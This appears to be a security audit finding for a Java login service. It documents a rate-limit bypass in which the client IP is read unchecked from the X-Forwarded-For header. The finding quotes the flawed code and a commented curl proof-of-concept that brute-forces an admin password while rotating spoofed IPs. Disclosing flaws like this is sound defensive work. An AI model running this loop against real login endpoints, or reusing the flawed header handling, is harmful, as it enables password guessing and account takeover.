// VUL-005: Login rate limit bypass via X-Forwarded-For spoofing
//
// LoginBruteforceLimiter key = email + "|" + ip
// Both CustomAuthenticationFilter and RateLimitingFilter resolve IP from
// X-Forwarded-For without validating the proxy chain.
//
// An attacker can brute-force passwords by rotating the spoofed IP value,
// bypassing the 5-attempts-per-10-minutes limit entirely.
//
// Vulnerable code:

private static String resolveClientIp(HttpServletRequest req) {
    String xForwardedFor = req.getHeader("X-Forwarded-For");
    // BUG: no check that the request passed through a trusted reverse proxy
    if (xForwardedFor != null && !xForwardedFor.isBlank()) {
        return xForwardedFor.split(",")[0].trim();
    }
    return req.getRemoteAddr();
}

private static String buildLimiterKey(String email, String ip) {
    return email.trim().toLowerCase() + "|" + ip;
}

// PoC — brute-force login rotating spoofed IP:
// for i in $(seq 1 100); do
//   curl -s -X POST http://localhost:8080/api/auth/login \
//     -H "Content-Type: application/json" \
//     -H "X-Forwarded-For: 10.0.0.$i" \
//     -d '{"email":"admin@paysystem.kg","password":"guess'$i'"}' | jq .
// done
